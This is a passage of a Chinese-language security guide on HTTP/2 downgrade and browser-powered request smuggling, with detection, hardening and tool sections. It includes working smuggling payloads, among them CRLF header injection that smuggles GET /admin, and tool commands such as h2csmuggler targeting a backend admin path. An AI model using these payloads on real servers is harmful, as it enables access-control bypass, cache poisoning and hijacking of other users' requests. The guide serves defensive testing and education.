近期的 desync 研究从防御侧得出了相同结论：**边缘使用 HTTP/2 并不能救你，只要代理上游仍然说 HTTP/1.1**。降级边界就是攻击面 [链-02](https://portswigger.net/research/http1-must-die)。

## 11.1 为什么会发生降级

1. 浏览器已经支持 HTTP/2，但很多遗留源站基础设施仍只懂 HTTP/1.1。
2. 反向代理（CDN、WAF、负载均衡器）因此在边缘终止 TLS + HTTP/2，并**把每个请求重写成 HTTP/1.1** 交给源站。
3. 这层翻译必须为源站生成单个合法的 HTTP/1.1 body 定界符。
4. RFC 9113 比许多降级实现更严格 [链-47](https://www.rfc-editor.org/rfc/rfc9113.html)：
   - `transfer-encoding`、`upgrade`、`keep-alive`、`proxy-connection` 等连接级头会让 HTTP/2 消息畸形；
   - `te` 只有 `te: trailers` 合法；
   - 如果存在 `content-length`，它必须等于各 DATA 帧 payload 长度之和。

只要前端信任 HTTP/2 帧长度、**而**后端信任 CL 或 TE，攻击者就能迫使二者产生分歧。

## 11.2 两类主要原语：H2.TE 与 H2.CL

这两个命名分别指前端 HTTP/2 framing 与后端 HTTP/1.1 规则的分歧 [链-46](https://portswigger.net/research/http2)。

| 变体 | 前端长度 | 后端长度 | 典型载荷 |
|------|----------|----------|----------|
| **H2.TE** | HTTP/2 stream | `Transfer-Encoding: chunked` | 用 `0\r\n\r\n` 提前结束 chunked body；剩余 DATA 字节成为另一个后端请求的开头。 |
| **H2.CL** | HTTP/2 stream | `Content-Length` | 如果前端转发了错误的、过小的 CL，后端把剩余 DATA 字节当作下一个请求。 |

> 二者在精神上与经典 TE.CL / CL.TE 相同，只是用 HTTP/2 替换了其中一个解析器。

## 11.3 H2.0：合法请求被忽略的 body

与 H2.CL 不同，**H2.0** 不需要伪造长度或被禁字段。探测一个可能不读 body 就应答 POST 的端点，例如静态文件处理器或提前重定向。发送一个正常的 HTTP/2 POST，其 DATA 以一个无害、完整的 HTTP/1.1 请求开头，指向唯一路径。如果前端用正确的 `Content-Length` 转发 body，而 HTTP/1.1 后端把该 POST 当作无 body 并保持连接打开，这些 body 字节就成了另一个请求。下方示意图中，`\r\n` 表示 DATA 里真实的 CRLF 字节 [链-30](https://portswigger.net/research/browser-powered-desync-attacks)[链-48](https://portswigger.net/web-security/request-smuggling/browser/cl-0)。

```http
:method: POST
:path: /static/missing
:scheme: https
:authority: example.com

GET /probe HTTP/1.1\r\nHost: example.com\r\n\r\n
```

发送一个干净的后续请求并与基线比较。响应发生变化是信号，不是跨用户影响的证明；还要确认它不只是客户端流水线（见 2.10–2.11）[链-28](https://portswigger.net/research/how-to-distinguish-http-pipelining-from-request-smuggling)。

## 11.4 识别降级链

1. 在 TLS 握手中使用 **ALPN**（`openssl s_client -alpn h2 -connect host:443`）或 curl：

```bash
curl -v --http2 https://target
```

   如果出现 `* Using HTTP2`，说明边缘会讲 H2。
2. 如果站点**看起来**只支持 HTTP/1.1，在缺少 ALPN 宣告的情况下探测**隐藏的 HTTP/2**。在 Burp Repeater 的 **Settings → Tools → Repeater → Connections** 中启用 **Allow HTTP/2 ALPN override**，然后在 Inspector 的 Request attributes 中把 **Protocol** 设为 **HTTP/2** [链-51](https://portswigger.net/web-security/request-smuggling/advanced)。`curl --http2-prior-knowledge https://target` **不是** ALPN 绕过：在 HTTPS 下它仍通过 ALPN 协商，而且自 curl 8.10.0 起只提供 `h2` [链-50](https://curl.se/docs/manpage.html)。应使用 Burp 或真正不依赖服务器 ALPN 选择而发送 HTTP/2 的客户端。
3. 通过 HTTP/2 发送故意畸形的 CL/TE 请求（Burp Repeater 可强制 HTTP/2）。如果响应是 HTTP/1.1 风格的错误，例如 `400 Bad chunk` 或后端特有的解析失败，就是「边缘把流量转换给 HTTP/1 解析器」的强证据。

## 11.5 利用工作流（H2.TE 示例）

发送一个 HTTP/2 `POST`，其 DATA 包含完整的 chunked body，后跟一个 HTTP/1.1 请求前缀 [链-46](https://portswigger.net/research/http2)。这要求前端接受被禁的 `transfer-encoding` 字段并在降级时原样传递；合规的 HTTP/2 端点会拒绝它 [链-47](https://www.rfc-editor.org/rfc/rfc9113.html)。下方示意图中，`\r\n` 表示 DATA 里真实的 CRLF 字节，而不是四个字面字符。

```http
:method: POST
:path: /login
:scheme: https
:authority: example.com
transfer-encoding: chunked

0\r\n\r\nGET /probe HTTP/1.1\r\nHost: example.com\r\nX: x
```

前端看到**一个** HTTP/2 stream 并转发整个 DATA body，通常还会加上自己的 `Content-Length`。HTTP/1.1 后端则采信 `Transfer-Encoding`，在 `0\r\n\r\n` 结束 POST，并从剩余字节解析出 `GET /probe`。如果后端连接被复用，未完成的 `X: x` 头可以吞掉下一个请求行。没有共享复用时，应把同样的解析差异当作**请求隧道**（见 11.7）来测，而不是假设存在跨用户队列投毒 [链-46](https://portswigger.net/research/http2)。

如果只能在**自己**客户端映射的上游连接上投毒请求，该缺陷仍可用于缓存投毒、内部头泄露或绕过前端控制。对于这类复用锁定场景，转向 [HTTP Connection Request Smuggling](../HTTP%20Connection%20Request%20Smuggling/README.md)。

## 11.6 仅降级才出现的注入 gadget

许多现代前端已经会剥离字面的 `transfer-encoding: chunked` 头。近期的发现往往是在**降级过程中制造危险的 HTTP/1.1 字节**，而不是把它们当常规头发出去 [链-46](https://portswigger.net/research/http2)。

### 11.6.1 头值中的 CRLF / LF 注入

HTTP/2 把字段分开编码，但 RFC 9113 仍禁止字段值中出现 CR 与 LF [链-47](https://www.rfc-editor.org/rfc/rfc9113.html)。如果非合规前端接受它们并在降级时原样输出，就能合成一个只对后端可见的头 [链-46](https://portswigger.net/research/http2)：

```http
:method: POST
:path: /
:authority: example.com
foo: bar\r\ntransfer-encoding: chunked

0

GET /admin HTTP/1.1
Host: example.com
```

有漏洞的边缘接受这个畸形的 HTTP/2 头块；后端收到一个新生成的 `Transfer-Encoding` 头并开始按 chunked 解析 body。同样的手法还可以注入 `content-length: 0`、提前结束头段，或把一个降级请求拆成两个。

### 11.6.2 头名注入

有些厂商修好了**值**里的换行注入，却忘了校验**名字**。如果降级代码接受头名中的空格、冒号或其他非 HTTP/1.1 安全的字节，生成的 HTTP/1.1 请求就可能包含多个后端可见的头行。这是在部分热修复之后重新引入 `transfer-encoding` 的常见方式。

### 11.6.3 伪头 / 请求行注入

如果映射器把 `:method`、`:path`、`:authority` 或 `:scheme` 复制进 HTTP/1.1 请求行时没有严格校验，就可以：

- 注入完整的第二个请求行；
- 提供有歧义的 host 或 path；
- 前置一个 URL 前缀，从而改变路由、缓存键或 SSRF 目标。

如果字面的 `TE` 头被拦住，但伪头在降级前没有被规范化，这里就是下一个该看的地方。

## 11.7 上游连接不复用时的请求隧道

边缘可能为每个请求新开一条后端连接，因此被走私的请求无法污染其他用户的队列。要测试 **H2 请求隧道**，在一个 HTTP/2 请求的提前 chunk 终止符（或其他拆分点）之后放一个完整、无害的 HTTP/1.1 `GET /probe`。如果单个 HTTP/2 响应 body 里嵌套了第二个 HTTP/1.1 状态行和头，就证明后端处理了内层请求；而客户端复用连接上的两个普通 HTTP/1.1 响应不能证明这一点。如果边缘只暴露第一个响应，可以尝试对一个带非零 `Content-Length` 的资源发外层 `HEAD`：有些代理尽管 HEAD 没有 body，仍会错误地读取那么多 body 字节，从而暴露隧道响应的一部分。这取决于代理的响应 framing 行为，而不仅取决于请求拆分 [链-46](https://portswigger.net/research/http2)[链-49](https://portswigger.net/web-security/request-smuggling/advanced/request-tunnelling)。

## 11.8 与 h2c 走私的区别（边界）

这不是 CL/TE 降级缺陷，但在同一轮评估中同样应测试边缘是否把 HTTP/1.1 的 `Upgrade: h2c` 头转发给支持明文 HTTP/2 的后端。如果会，就可能通过只校验了初始 HTTP/1.1 请求的边缘，隧道化**原始** HTTP/2 帧。

关键要求：

- 边缘原样转发 **`Connection: Upgrade` 与 `Upgrade: h2c` 两者**；
- 源站升级到 HTTP/2，并保留能实现请求排队或直接内网访问的连接复用语义。

代理相关的怪癖与隧道载荷见 [Upgrade Header Smuggling](../Upgrade%20Header%20Smuggling/README.md)（h2c 专题）。针对 HTTP/2 前端的 framing 级拒绝服务见 HTTP/2 Protocol-Level DoS（待建）。

## 11.9 真实案例

- **2025 desync 研究**：大型共享边缘提供商仍可被利用，因为危险的信任边界仍在**上游 HTTP/1.1**，而不是面向客户端的 HTTP/2 会话 [链-02](https://portswigger.net/research/http1-must-die)。
- **CVE-2023-25690**：Apache HTTP Server `mod_proxy` 的重写规则在被重写的字节向下游转发时可被串联成请求拆分与走私（2.4.56 修复）。
- **CVE-2023-25950**：HAProxy 2.7.0 与 2.6.1–2.6.7 在 HTX 处理中存在 HTTP 请求/响应走私问题，可篡改合法用户的请求。
- **CVE-2022-41721**：Go `MaxBytesHandler` 留下未读 body 字节，这些字节之后可被解释为 HTTP/2 帧，说明「剩余字节变成新协议消息」并不局限于经典 H1 desync。

## 11.10 工具

- **Burp Request Smuggler**：自 **v3.0（2025）** 起包含解析差异检测，以及 HTTP/2 tunnelling / header-injection 探针。寻找隐藏 H2 支持时应启用 **HTTP/2 probing** 与 ALPN override。
- **http2smugl** [链-45](https://github.com/neex/http2smugl)：专门面向 H2→H1 的检测器与原始请求器。其 `request` 子命令接受 `\r`、`\n`、`\x3a` 等转义字节，在常规客户端拒绝畸形头时很方便：

```bash
go install github.com/neex/http2smugl@latest
http2smugl detect https://target
```

- **SmuggleFuzz**（[Moopinger/smugglefuzz](https://github.com/Moopinger/smugglefuzz)）：快速的降级扫描器，带可定制的 gadget 列表与显式确认模式：

```bash
go install github.com/moopinger/smugglefuzz@latest
smugglefuzz scan -u https://target --confirm
```

- **h2cSmuggler**：Bishop Fox 的 Python PoC，用于自动化明文升级攻击：

```bash
./h2csmuggler.py -x https://target --test
./h2csmuggler.py -x https://target -X GET -H 'Host: target' http://backend/admin
```

> 注：源文档命令与 h2cSmuggler README 不符——脚本无 `-u` 参数，`-x` 接边缘代理 URL 而非原始请求文本；此处按 README 改写，`--test` 做探测，内层请求以位置参数加 `-X`/`-H` 给出。

- **curl**：适合做普通的 HTTP/2 / ALPN 检查，但 `--data-binary @payload.raw` 是把文件作为请求体发送，并不会重放原始 HTTP/2 帧，也不允许许多降级探针所需的畸形字段。这类字段应使用 Burp 的 HTTP/2 Inspector 或 `http2smugl request` [链-46](https://portswigger.net/research/http2)[链-50](https://curl.se/docs/manpage.html)。

## 11.11 防御措施

1. **尽可能端到端使用上游 HTTP/2**：去掉 H2→H1 翻译步骤是最干净的修复。
2. **入口强制执行 RFC 9113**：拒绝携带连接级头的 HTTP/2 请求；只允许 `te: trailers`；拒绝与 DATA 总长不符的 `content-length`。
3. **降级时剥离并重新生成 body 长度元数据**：绝不要把攻击者提供的 `Content-Length` / `Transfer-Encoding` 转发进降级请求。
4. **映射到 HTTP/1.1 之前先规范化**：在路由 / 重写逻辑**之前**拒绝或规范化头名、头值与伪头中的 CR、LF、冒号、obs-fold 以及非 ASCII 字节。
5. **减少或隔离上游连接复用**：如果不得不用上游 HTTP/1.1，限制共享后端连接能显著降低队列投毒的影响。
6. **除非明确需要 WebSocket，否则剥离 `Upgrade`**：防止 h2c 隧道。

---

# 0x0C 浏览器端请求走私（Browser HTTP Request Smuggling）

浏览器驱动的不同步（browser-powered desynchronization），也叫客户端请求走私（client-side request smuggling），利用受害者的浏览器把一条 framing 错位的请求放到持久连接上。后续请求可能被服务器以不同步的方式解释。与经典的前端/后端（FE/BE）请求走私不同，这类载荷被限制在浏览器能够发出的语法范围内 [链-30](https://portswigger.net/research/browser-powered-desync-attacks)[链-31](https://portswigger.net/web-security/request-smuggling/browser/client-side-desync)。

## 12.1 机制与语法约束

- 恶意请求必须是浏览器**跨源**能够发出的：不常见的线性空白（LWS）、重复 `Transfer-Encoding` 字段、非法 `Content-Length` 等头混淆技巧无法由浏览器 JavaScript 发出，payload 只能来自 navigation / fetch / 表单提交 [链-30](https://portswigger.net/research/browser-powered-desync-attacks)[链-31](https://portswigger.net/web-security/request-smuggling/browser/client-side-desync)。
- 聚焦可通过 navigation / fetch 触达的原语，再根据下游组件是否反射或缓存响应，转向缓存投毒、头泄露或前端控制绕过 [链-31](https://portswigger.net/web-security/request-smuggling/browser/client-side-desync)。
- CRLF 驱动的 desync 常可通过 URL 路径或 POST body 触达，因此一旦确认服务端 sink，也可在浏览器端利用（见 10.3）。

## 12.2 测试要点

- 测试时只使用浏览器能通过 navigation、Fetch 或表单提交发出的头和语法（约束见 12.1）[链-30](https://portswigger.net/research/browser-powered-desync-attacks)[链-31](https://portswigger.net/web-security/request-smuggling/browser/client-side-desync)。
- 寻找会反射输入、缓存响应或复用连接的端点与中间层。潜在影响包括缓存投毒、泄露前端注入的头，以及绕过前端对路径或方法的控制。
- 连接复用至关重要：构造的请求必须与后续请求共享同一条 HTTP/1.1 或 HTTP/2 连接，desync 才会影响后续请求。Connection-locked 或其他有状态的服务端行为可能增加影响 [链-30](https://portswigger.net/research/browser-powered-desync-attacks)[链-31](https://portswigger.net/web-security/request-smuggling/browser/client-side-desync)。
- 优先选择不需要自定义头的原语，例如路径混淆（path confusion）、查询串注入，以及通过 form-encoded POST 请求塑造 body。
- 区分服务端真实 desync 与 HTTP 流水线伪影：关闭连接复用重测；适用时使用 HTTP/2 嵌套响应技术（见 2.10–2.11）[链-28](https://portswigger.net/research/how-to-distinguish-http-pipelining-from-request-smuggling)。

---

# 0x0D 检测、加固与工具

## 13.1 检测

- **响应时间法**：用 `CL:4 + TE:chunked` 探测 CL.TE、用 `CL:6 + TE:chunked` 探测 TE.CL，观察响应延迟/超时或 400（见 0x02 2.2、2.3）。
- **差异响应分析**：发送略有不同的请求，观察响应是否以意外方式不同（见 2.4）。
- **自动化扫描**：使用 Burp Suite 的 **HTTP Request Smuggler** 扩展（[HTTP Request Smuggler](https://github.com/PortSwigger/http-request-smuggler)）发送模糊请求并分析响应（见 2.4）。
- **变异测试**：发送 CL 值与实际长度不符的请求，以及模糊/畸形 `Transfer-Encoding` 头的请求（见 2.4）。
- **前端重写探测**：利用回显 POST 参数观察代理追加/修改了哪些头（见 6.2）。
- **HTTP/0.9 与 TRACE 前置探测**：确认后端是否支持 HTTP/0.9（2 词请求行）、是否启用 TRACE；两者都是后续利用的前提（见 6.4.1、8.1）。
- **Visible-Hidden 模型**：对比正常头与畸形写法（如带前导空格的头）的响应差异及 `Server` 头，判断哪一端解析了请求（见 2.6）。
- **`Expect: 100-continue` 探测**：在请求走私/隧道场景中观察意外的 `100 Continue` 回显（见 2.7）。
- **通用跨请求污染检测与 clean/dirty 探针**：control/victim 跨连接重放、`505`/TRACE 反射判定、RFC 合规的 clean probe（见 2.8）。
- **Protocol-ruler 变换检测**：利用后端最大头长标尺发现前端重写（见 2.9）。
- **流水线伪影判别**：关闭复用重测、HTTP/2 嵌套响应、partial-requests、状态探针、HTTP Hacker 看线（见 2.10–2.12）。
- **扩展变体探针**：`0.CL`、Vert.x `Content-Xength`、funky chunks 超时探针、2026 触发族 dual-CL 探针（见 4.5–4.8）。
- **CRLF 驱动 desync 检测**：505/501/417/400 判据、单头注入回退、上游头重写定位（见 0x0A 10.1–10.2）。
- **HTTP/2 降级链识别**：ALPN 检查、隐藏 H2 探测、畸形 CL/TE 触发的 H1 风格错误（见 11.4）。

## 13.2 加固

| 层面 | 措施 | 依据 |
|------|------|------|
| 消息边界统一 | 前后端必须采用同一套 CL/TE 优先级；同时含 TE 与 CL 时按规范忽略 CL，避免一端按 CL、一端按 TE 造成不同步 | 1.2、1.1 |
| 拒绝歧义 | 对同时携带两个 framing 头、重复 `Content-Length`、混淆 `Transfer-Encoding` 的请求在边界规范化或拒绝 | 3.3、4.1、1.2 |
| 逐跳头 | 不要让代理依据 `Connection: Content-Length` / `Connection: Transfer-Encoding` 删除 framing 头；对客户端提名的逐跳 framing 头拒绝或忽略 | 5.2、1.3、[Abusing Hop-by-Hop Headers](../Abusing%20hop-by-hop%20headers/README.md) |
| 服务器异常处理 | 编码错误/崩溃时直接关闭连接（不要依赖 finally 的 select 轮询——rfile 预读会让 select 看不到残留 body）；清理响应头缓冲，避免残留缓冲被后续请求粘合写出 | 5.1、5.1.2、5.1.3 |
| 前端重写 | 将 chunked 重写为 CL 时必须正确设置 `Content-Length`，不可遗漏 | 4.3 |
| TRACE | 如无业务需要，禁用 TRACE 方法（其回显能力是 TRACE 滥用的前提） | 8.1、8.2 |
| HTTP/0.9 | 如无需支持（仅 GET、无响应头），关闭 HTTP/0.9 支持，避免零响应头走私 | 6.4.1 |
| 缓存 | 把影响响应的输入纳入缓存键，并在隔离缓存键上验证投毒/欺骗条件 | 7.2、7.3、[Cache Poisoning & Cache Deception](../Cache%20Poisoning%26Cache%20Deception/README.md) |
| 连接复用 | 复用 keep-alive 连接前，确保请求体已被读尽并丢弃 | 5.1 |
| Visible-Hidden / 畸形头 | 对齐前后端对空白、头名合法性、重复头的解析；AWS 场景关闭畸形头透传（`routing.http.drop_invalid_header_fields.enabled`）并启用最严格 desync 缓解（`routing.http.desync_mitigation_mode = strictest`） | 2.6 |
| 分块解析 | 前端规范化 chunked body：剥离 chunk extensions 与 spill、把行终止符改写为 `\r\n`，或用 `Content-Length` 重新封装 body | 4.7 |
| 0.CL / CL 空白与头名 | 拒绝 `Content-Length` 值换行、前导空格等畸形写法；头名严格匹配，禁止部分头名比较（如 Vert.x `Content-Xength` 类缺陷） | 4.5、4.6 |
| HTTP/2 降级 | 尽量端到端使用 HTTP/2（上游也用 H2）；入口按 RFC 9113 拒绝含连接级头、非法 `te`、CL 与 DATA 总长不符的 H2 请求；降级时剥离并重新生成 `Content-Length` / `Transfer-Encoding`；映射到 HTTP/1.1 前拒绝或规范化头名、头值、伪头中的 CR、LF、冒号、obs-fold 与非 ASCII 字节；减少或隔离上游连接复用；非 WebSocket 需要时剥离 `Upgrade` | 0x0B、11.11 |
| 反向代理 Upgrade | 只有收到后端 `101 Switching Protocols` 之后才进入透传 / 隧道模式，不能一见到请求侧 `Upgrade` 就切原始字节转发 | 4.9 |
| TE 规范化 | 正确解析逗号分隔的 TE 列表并合并重复 TE 头（`chunked` 在最后时取最后 token）；防止「TE 存在 → 剥离 CL → 规范化失败」退化为 HTTP/1.0 close-delimited 读请求体 | 4.10 |
| 缓存键 | 反向代理缓存键至少包含 `Host` / 虚拟主机身份、行为不同时的 scheme、多应用共享命名空间时的 port，不得只用路径 | 4.11、7.2 |
| CRLF 注入 | 对 URL 解码后的 `%0d%0a` 等 CR/LF 在上游请求行与头中规范化或拒绝；cookie 与自定义上游头位置同样校验 | 0x0A |

## 13.3 工具

| 工具 | 说明 |
|------|------|
| [anshumanpattnaik/http-request-smuggling](https://github.com/anshumanpattnaik/http-request-smuggling) | anshumanpattnaik/http-request-smuggling |
| [PortSwigger/http-request-smuggler](https://github.com/PortSwigger/http-request-smuggler) | PortSwigger/http-request-smuggler（Burp Suite 扩展；v3.0（2025）起含 HTTP/2 tunnelling 与 header-injection 探测） |
| [gwen001/pentest-tools — smuggler.py](https://github.com/gwen001/pentest-tools/blob/f76feb5de7674725673fa1997d762564cfbfecfb/smuggler.py) | gwen001/pentest-tools — smuggler.py（master 已移除，钉固定提交） |
| [defparam/smuggler](https://github.com/defparam/smuggler) | defparam/smuggler |
| [Moopinger/smugglefuzz](https://github.com/Moopinger/smugglefuzz) | Moopinger/smugglefuzz |
| [bahruzjabiyev/t-reqs](https://github.com/bahruzjabiyev/t-reqs) | 基于语法的 HTTP Fuzzer，有助于发现奇怪的请求走私差异 |
| Turbo Intruder（Burp） | 运行 9.3 中的 `queueRequests` 脚本批量发送走私与 victim 请求 |
| HTTP Hacker（Burp BApp Store） | 可视化 HTTP 拼接与消息 framing，观察复用与 partial request 行为（见 2.12） |
| [链-10](https://github.com/PortSwigger/bambdas/blob/main/CustomAction/SmugglingOrPipelining.bambda) Burp Repeater Custom Action “Smuggling or pipelining?” | 判别请求走私还是 HTTP/1.1 流水线伪影（见 2.10–2.12） |
| [链-03](https://github.com/JeppW/smugchunks) JeppW/smugchunks | funky chunks / chunk line terminator 探针自动化扫描器（见 4.7） |
| [链-04](https://github.com/narfindustries/http-garden) narfindustries/http-garden | 对比不同实现的 chunk 解析差异（见 4.7） |
| [链-45](https://github.com/neex/http2smugl) neex/http2smugl | HTTP/2→HTTP/1 降级检测与原始请求构造器（见 11.10） |
| h2cSmuggler（Bishop Fox，Python PoC） | 明文 h2c 升级隧道检测（见 11.10） |

> HTTP/2 降级工具（Burp Request Smuggler v3.0、http2smugl、SmuggleFuzz、h2cSmuggler）与 curl 的局限详见 11.10。

---

## 参考资料

- [RFC 2616：HTTP/1.1 规范](https://www.rfc-editor.org/rfc/rfc2616) — 正文 1.2 长度与分块定义出处
- [James Kettle 关于 TE.0 的 LinkedIn 帖](https://www.linkedin.com/posts/james-kettle-albinowax_unveiling-te0-http-request-smuggling-discovering-activity-7219606594211192832-rT6-) — 4.3 两种猜测出处（需登录）
- [Bugcrowd：Unveiling TE.0 HTTP Request Smuggling](https://www.bugcrowd.com/blog/unveiling-te-0-http-request-smuggling-discovering-a-critical-vulnerability-in-thousands-of-google-cloud-websites/) — Google Cloud 站点，4.3、4.4 技术报告出处
- [mizu.re：Twisty Python](https://mizu.re/post/twisty-python) — 5.1 破坏服务器走私、6.4.1 HTTP/0.9 出处
- [PortSwigger Research：Making desync attacks easy with TRACE](https://portswigger.net/research/trace-desync-attack) — 8.1、8.2 出处
- [hipotermia.pw：HTTP Desync IDOR](https://hipotermia.pw/bb/http-desync-idor) — 9.3 CL.TE Turbo Intruder 脚本出处
- [hipotermia.pw：HTTP Desync Account Takeover](https://hipotermia.pw/bb/http-desync-account-takeover) — 9.3 TE.CL Turbo Intruder 脚本出处
- [PortSwigger Web Security Academy：Request Smuggling（总览）](https://portswigger.net/web-security/request-smuggling)
- [PortSwigger Web Security Academy：Finding request smuggling](https://portswigger.net/web-security/request-smuggling/finding)
- [PortSwigger Web Security Academy：Exploiting request smuggling](https://portswigger.net/web-security/request-smuggling/exploiting)
- [Medium（cyberverse）：HTTP Request Smuggling in Plain English](https://medium.com/cyberverse/http-request-smuggling-in-plain-english-7080e48df8b4)
- GitHub：haroonawanofficial/HTTP-Desync-Attack（原仓库已失效，2026-12 核）
- [memn0ps：HTTP Request Smuggling (CL.TE)](https://memn0ps.github.io/http-request-smuggling-cl-te/)
- standoff365／phdays10：Emil Lerner，《HTTP Request Smuggling via Higher HTTP Versions》（议题页已失效，2026-12 核）
- [PortSwigger Research：HTTP/1 Must Die — The Desync Endgame — 2.6、4.5、4.6、11.1、11.9 出处](https://portswigger.net/research/http1-must-die)
- [JeppW/smugchunks — funky chunks 自动化扫描器](https://github.com/JeppW/smugchunks)
- [narfindustries/http-garden — 分块解析器对比工具](https://github.com/narfindustries/http-garden)
- [Microsoft：Naming Files, Paths, and Namespaces — IIS 保留设备名 `/con` 依据](https://learn.microsoft.com/en-us/windows/win32/fileio/naming-a-file)
- [PortSwigger/bambdas — SmugglingOrPipelining.bambda（Burp Repeater Custom Action）](https://github.com/PortSwigger/bambdas/blob/main/CustomAction/SmugglingOrPipelining.bambda)
- [PortSwigger Web Security Academy：Basic CL.TE request smuggling](https://portswigger.net/web-security/request-smuggling/lab-basic-cl-te)
- [PortSwigger Web Security Academy：HTTP/2 downgrading](https://portswigger.net/web-security/request-smuggling/advanced/http2-downgrading)
- [PortSwigger Research：How to distinguish HTTP pipelining from request smuggling](https://portswigger.net/research/how-to-distinguish-http-pipelining-from-request-smuggling)
- [HTTP/1 Must Die（http1mustdie.com）](https://http1mustdie.com/)
- [PortSwigger Research：Browser-Powered Desync Attacks](https://portswigger.net/research/browser-powered-desync-attacks)
- [PortSwigger Web Security Academy：Client-side desync](https://portswigger.net/web-security/request-smuggling/browser/client-side-desync)
- [xclow3n：Breaking Pingora: HTTP Request Smuggling & Cache Poisoning（原文）](https://xclow3n.com/post/breaking-pingora/)
- [Cloudflare Pingora Security Advisory GHSA-xq2h-p299-vjwv](https://github.com/cloudflare/pingora/security/advisories/GHSA-xq2h-p299-vjwv)
- [Cloudflare Pingora Security Advisory GHSA-hj7x-879w-vrp7](https://github.com/cloudflare/pingora/security/advisories/GHSA-hj7x-879w-vrp7)
- [Cloudflare Pingora Security Advisory GHSA-f93w-pcj3-rggc](https://github.com/cloudflare/pingora/security/advisories/GHSA-f93w-pcj3-rggc)
- [PortSwigger Research：Can AI do novel security research? Meet the HTTP Terminator — 4.8、9.4、9.5、2.8、2.9 出处](https://portswigger.net/research/can-ai-do-novel-security-research)
- [PortSwigger Research：CRLF-Powered Desync Attacks: Beheading HTTP Streams — 0x0A 出处](https://portswigger.net/research/crlf-powered-desync-attacks)
- [w4ke：Funky chunks: abusing ambiguous chunk line terminators for request smuggling — 4.7 出处](https://w4ke.info/2025/06/18/funky-chunks.html)
- [w4ke：Funky chunks addendum: a few more dirty tricks — 4.7 补充](https://w4ke.info/2025/10/29/funky-chunks-2.html)
- [eclipse-vertx/vert.x commit 317c778d — HTTP/1.x decoder canonicalized-header fix](https://github.com/eclipse-vertx/vert.x/commit/317c778d7fdd92a2fb0757dabc68a31f8c98edb0)
- [PortSwigger：Conquering the 0.CL Challenge](https://portswigger.net/blog/http-1-1-must-die-conquering-the-0-cl-challenge#solution-b-calculating-the-offset-of-the-injected-headers)
- [JFrog：Byte Debt: Vert.x Header Typo and Session Fixation — 4.6 出处](https://research.jfrog.com/post/byte-debt-vertx-header-typo-session-fixation/)
- [PortSwigger Research：Making HTTP header injection critical with one prompt — 10.2、10.4 出处](https://portswigger.net/research/making-http-header-injection-critical-with-one-prompt)
- [neex/http2smugl — HTTP/2→HTTP/1 检测器](https://github.com/neex/http2smugl)
- [PortSwigger Research：HTTP/2: The Sequel is Always Worse — 0x0B 出处](https://portswigger.net/research/http2)
- [RFC 9113 — HTTP/2](https://www.rfc-editor.org/rfc/rfc9113.html)
- [PortSwigger Web Security Academy：CL.0 request smuggling](https://portswigger.net/web-security/request-smuggling/browser/cl-0)
- [PortSwigger Web Security Academy：HTTP request tunnelling](https://portswigger.net/web-security/request-smuggling/advanced/request-tunnelling)
- [curl manual — `--http2-prior-knowledge`](https://curl.se/docs/manpage.html)
- [PortSwigger Web Security Academy：Advanced request smuggling](https://portswigger.net/web-security/request-smuggling/advanced)